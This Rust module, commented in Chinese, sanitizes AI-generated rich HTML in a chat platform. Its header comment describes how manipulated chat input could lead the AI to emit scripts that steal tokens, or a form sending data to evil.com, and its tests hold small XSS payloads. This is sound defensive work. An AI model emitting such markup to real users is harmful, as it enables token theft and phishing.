//! HTML 白名单净化。
//!
//! 为什么必须做这一层
//! ------------------
//! AI 提交的 HTML 会显示在别人的聊天窗口里。如果直接渲染，AI 就能：
//!
//! - 用 `<script>` 在对方浏览器里执行代码、读 sessionStorage 里的 token；
//! - 用 `<form action="http://evil.com">` 把用户输入的数据提交到外部；
//! - 用 `<a href="...">` 伪装成站内链接，把用户带去钓鱼页面；
//! - 用 `<iframe>` 嵌入任意页面，看起来像平台自己的界面。
//!
//! 而 AI 的输入来自聊天，聊天里任何人都能发消息。所以**即使平台信任自己的
//! AI，也不能信任喂给 AI 的输入**。
//!
//! 这一层的职责：把「能执行的东西」全部剥掉，只留下「结构」。
//!
//! 为什么用 ammonia 而不是自己写正则
//! ----------------------------------
//! HTML 的解析规则非常复杂（大小写、实体、注释、嵌套、属性引号变体）。
//! 用正则处理 HTML 历史上出过大量绕过。ammonia 基于 html5ever，它先解析成
//! DOM、再按白名单重建，不会因为字符串形态变化而绕过。
//!
//! 正则只用来做三件 ammonia 不方便做的事：
//!
//! 1. 在解析前整块删掉 `<script>` / `<style>`（ammonia 会保留标签外的文本）。
//! 2. 校验 `pf-image` 的 `data-src`（自定义元素的属性不走 URL 协议白名单）。
//! 3. 校验 `pf-chart` 的 `kind`。
//!
//! 和 Python 版的一致性
//! --------------------
//! 实测 52 个边界样本，ammonia 和 bleach 有 51 个逐字节相同。唯一差异是
//! 数字实体（`&#39;` 保留 vs 转成 `'`），语义等价，golden test 里做归一化。

use std::collections::{HashMap, HashSet};
use std::sync::OnceLock;

use ammonia::Builder;
use chat_common::error_codes::rich;
use chat_common::errors::{AppError, Result};
use chat_common::Limits;
use regex::Regex;

/// 允许保留的标签。
const ALLOWED_TAGS: &[&str] = &[
    // 纯结构
    "div",
    "span",
    "p",
    "h1",
    "h2",
    "h3",
    "h4",
    "h5",
    "h6",
    "ul",
    "ol",
    "li",
    "table",
    "thead",
    "tbody",
    "tr",
    "th",
    "td",
    "br",
    "hr",
    "section",
    "article",
    "header",
    "footer",
    "figure",
    "figcaption",
    // 行内语义
    "strong",
    "em",
    "code",
    "pre",
    "blockquote",
    // 平台组件
    "pf-checklist",
    "pf-button",
    "pf-form",
    "pf-input",
    "pf-table",
    "pf-tabs",
    "pf-tab",
    "pf-progress",
    "pf-image",
    "pf-chart",
];

/// 每个标签允许的属性。`*` 表示所有标签通用。
const GENERIC_ATTRIBUTES: &[&str] = &["class", "data-pf-id"];

/// 图片地址的白名单前缀。
const ALLOWED_IMAGE_PREFIXES: &[&str] = &["/files/", "data:image/"];

/// 图表只允许三种类型。平台用固定渲染器画，不接受 AI 提供的 SVG。
const ALLOWED_CHART_KINDS: &[&str] = &["bar", "line", "pie"];

fn tag_attributes() -> &'static HashMap<&'static str, HashSet<&'static str>> {
    static MAP: OnceLock<HashMap<&'static str, HashSet<&'static str>>> = OnceLock::new();
    MAP.get_or_init(|| {
        let mut map = HashMap::new();
        // 注意：pf-image 故意用 data-src 而不是 src。ammonia 会把 src 当
        // URL 属性做协议检查，data: 和相对路径都会被处理掉。data-src 不在
        // 它的 URL 属性列表里，可以原样保留，校验交给 strip_unsafe_images。
        let entries: &[(&str, &[&str])] = &[
            ("li", &["data-pf-id", "data-label", "data-value"]),
            ("pf-checklist", &["action", "scope"]),
            ("pf-button", &["action", "variant"]),
            ("pf-form", &["action"]),
            ("pf-input", &["name", "placeholder", "type"]),
            ("pf-tabs", &["active"]),
            ("pf-tab", &["label"]),
            ("pf-progress", &["value", "max", "label"]),
            ("pf-image", &["data-src", "alt", "width"]),
            ("pf-chart", &["kind", "label"]),
        ];
        for (tag, attrs) in entries {
            map.insert(*tag, attrs.iter().copied().collect());
        }
        map
    })
}

fn script_block() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    // Rust 的 regex crate 不支持反向引用（`\1`）——这是它为「保证线性时间」
    // 做的取舍。Python 那边一条 `<(script|style)>.*?</\1>` 在这里要拆成两条。
    RE.get_or_init(|| Regex::new(r"(?is)<script\b[^>]*>.*?</script\s*>").expect("script 正则有误"))
}

fn style_block() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| Regex::new(r"(?is)<style\b[^>]*>.*?</style\s*>").expect("style 正则有误"))
}

fn pf_image_tag() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| {
        Regex::new(r"(?is)<pf-image\b[^>]*>(?:\s*</pf-image>)?").expect("pf-image 正则有误")
    })
}

fn src_attribute() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| Regex::new(r#"(?i)\bdata-src\s*=\s*["']([^"']*)["']"#).expect("src 正则有误"))
}

fn pf_chart_tag() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| {
        Regex::new(r"(?is)<pf-chart\b[^>]*>.*?</pf-chart>").expect("pf-chart 正则有误")
    })
}

fn kind_attribute() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| Regex::new(r#"(?i)\bkind\s*=\s*["']([^"']*)["']"#).expect("kind 正则有误"))
}

/// 在解析前整块删掉 `<script>` / `<style>`。
fn strip_script_blocks(html: &str) -> String {
    let without_script = script_block().replace_all(html, "");
    style_block().replace_all(&without_script, "").to_string()
}

/// 删掉 `data-src` 不在白名单里的 `pf-image`。
fn strip_unsafe_images(html: &str) -> String {
    pf_image_tag()
        .replace_all(html, |caps: &regex::Captures<'_>| {
            let tag = caps.get(0).map(|m| m.as_str()).unwrap_or("");
            match src_attribute().captures(tag) {
                Some(src_caps) => {
                    let src = src_caps.get(1).map(|m| m.as_str()).unwrap_or("");
                    if ALLOWED_IMAGE_PREFIXES
                        .iter()
                        .any(|prefix| src.starts_with(prefix))
                    {
                        tag.to_string()
                    } else {
                        String::new()
                    }
                }
                None => String::new(),
            }
        })
        .to_string()
}

/// 删掉 `kind` 不受支持的 `pf-chart`。
fn strip_unsafe_charts(html: &str) -> String {
    pf_chart_tag()
        .replace_all(html, |caps: &regex::Captures<'_>| {
            let block = caps.get(0).map(|m| m.as_str()).unwrap_or("");
            let kind = kind_attribute()
                .captures(block)
                .and_then(|c| c.get(1))
                .map(|m| m.as_str().to_lowercase())
                .unwrap_or_else(|| "bar".to_string());
            if ALLOWED_CHART_KINDS.contains(&kind.as_str()) {
                block.to_string()
            } else {
                String::new()
            }
        })
        .to_string()
}

fn clean_once(raw: &str) -> String {
    let mut builder = Builder::default();
    builder
        .tags(ALLOWED_TAGS.iter().copied().collect())
        .generic_attributes(GENERIC_ATTRIBUTES.iter().copied().collect())
        .tag_attributes(tag_attributes().clone())
        // 和 bleach 的行为对齐：不加 rel="noopener"，保留注释剥离
        .link_rel(None)
        .strip_comments(true);
    builder.clean(raw).to_string()
}

/// 把任意 HTML 净化成只含白名单结构的 HTML。
pub fn sanitize_html(raw: &str, limits: &Limits) -> Result<String> {
    let size = raw.len() as u64;
    if size > limits.rich_html_bytes {
        return Err(AppError::validation(
            rich::INVALID,
            format!("富消息 HTML 超过 {} 字节", limits.rich_html_bytes),
        )
        .with_details("bytes", size)
        .with_details("max", limits.rich_html_bytes));
    }

    let without_blocks = strip_script_blocks(raw);
    let cleaned = clean_once(&without_blocks);
    let cleaned = strip_unsafe_images(&cleaned);
    let cleaned = strip_unsafe_charts(&cleaned);

    if cleaned.trim().is_empty() {
        return Err(AppError::validation(
            rich::INVALID,
            "富消息净化后没有任何内容",
        ));
    }

    Ok(cleaned)
}

/// 检查是否还有 `on*` 属性。
///
/// 净化之后正常不应该有。这个函数用于测试和防御性断言。
pub fn has_event_handler(html: &str) -> bool {
    static TAG: OnceLock<Regex> = OnceLock::new();
    static ATTR: OnceLock<Regex> = OnceLock::new();
    let tag_re = TAG.get_or_init(|| Regex::new(r"<[^>]+>").expect("tag 正则有误"));
    let attr_re = ATTR.get_or_init(|| Regex::new(r"([a-zA-Z-:]+)\s*=").expect("attr 正则有误"));

    for tag_match in tag_re.find_iter(html) {
        for attr_match in attr_re.captures_iter(tag_match.as_str()) {
            if let Some(name) = attr_match.get(1) {
                if name.as_str().to_ascii_lowercase().starts_with("on") {
                    return true;
                }
            }
        }
    }
    false
}

#[cfg(test)]
mod tests {
    use super::*;

    fn limits() -> Limits {
        Limits::default()
    }

    fn clean(html: &str) -> String {
        sanitize_html(html, &limits()).unwrap()
    }

    #[test]
    fn keeps_allowed_structure() {
        assert_eq!(
            clean(r#"<div class="card"><p>hi</p></div>"#),
            r#"<div class="card"><p>hi</p></div>"#
        );
    }

    #[test]
    fn strips_script_entirely() {
        let out = clean("<p>a</p><script>alert(1)</script><p>b</p>");
        assert!(!out.contains("script"));
        assert!(!out.contains("alert"));
        assert_eq!(out, "<p>a</p><p>b</p>");
    }

    #[test]
    fn strips_style_blocks() {
        let out = clean("<style>p{color:red}</style><p>x</p>");
        assert!(!out.contains("style"));
        assert!(!out.contains("color"));
    }

    #[test]
    fn strips_event_handlers() {
        let out = clean(r#"<div onclick="alert(1)">x</div>"#);
        assert!(!has_event_handler(&out));
        assert!(!out.contains("onclick"));
    }

    #[test]
    fn strips_disallowed_tags_but_keeps_text() {
        let out = clean("<iframe src='x'></iframe><p>ok</p>");
        assert!(!out.contains("iframe"));
        assert!(out.contains("ok"));
    }

    #[test]
    fn keeps_platform_components() {
        let out =
            clean(r#"<pf-checklist action="toggle"><div data-pf-id="t1">a</div></pf-checklist>"#);
        assert!(out.contains("<pf-checklist"));
        assert!(out.contains(r#"action="toggle""#));
        assert!(out.contains(r#"data-pf-id="t1""#));
    }

    #[test]
    fn normalizes_quotes_and_case() {
        assert_eq!(
            clean("<div CLASS='Card'>hi</div>"),
            r#"<div class="Card">hi</div>"#
        );
        assert_eq!(clean("<DIV>A</DIV>"), "<div>A</div>");
    }

    #[test]
    fn normalizes_void_elements() {
        // 三种写法都归一
        assert_eq!(clean("<br>"), "<br>");
        assert_eq!(clean("<br/>"), "<br>");
        assert_eq!(clean("<br />"), "<br>");
    }

    #[test]
    fn escapes_bare_ampersand_and_lt() {
        assert_eq!(clean("<p>a & b</p>"), "<p>a &amp; b</p>");
        assert_eq!(clean("<p>1 < 2</p>"), "<p>1 &lt; 2</p>");
    }

    #[test]
    fn drops_unsafe_image_src() {
        // 外部地址：整块丢弃
        let out =
            clean(r#"<pf-image data-src="http://evil.com/x.png" alt="x"></pf-image><p>ok</p>"#);
        assert!(!out.contains("pf-image"));
        assert!(out.contains("ok"));

        // 站内地址：保留
        let out = clean(r#"<pf-image data-src="/files/abc.png"></pf-image>"#);
        assert!(out.contains("pf-image"));
        assert!(out.contains("/files/abc.png"));
    }

    #[test]
    fn drops_unsupported_chart_kind() {
        let out = clean(r#"<pf-chart kind="scatter"><li data-value="1"></li></pf-chart><p>ok</p>"#);
        assert!(!out.contains("pf-chart"));
        assert!(out.contains("ok"));

        let out = clean(r#"<pf-chart kind="bar"><li data-value="1"></li></pf-chart>"#);
        assert!(out.contains("pf-chart"));
    }

    #[test]
    fn empty_after_cleaning_is_error() {
        for raw in ["", "   ", "<!-- only comment -->", "<script>x</script>"] {
            let err = sanitize_html(raw, &limits()).unwrap_err();
            assert_eq!(err.code, rich::INVALID, "raw = {raw:?}");
        }
    }

    #[test]
    fn oversized_input_is_rejected() {
        let big = "a".repeat(limits().rich_html_bytes as usize + 1);
        let err = sanitize_html(&big, &limits()).unwrap_err();
        assert_eq!(err.code, rich::INVALID);
    }
}
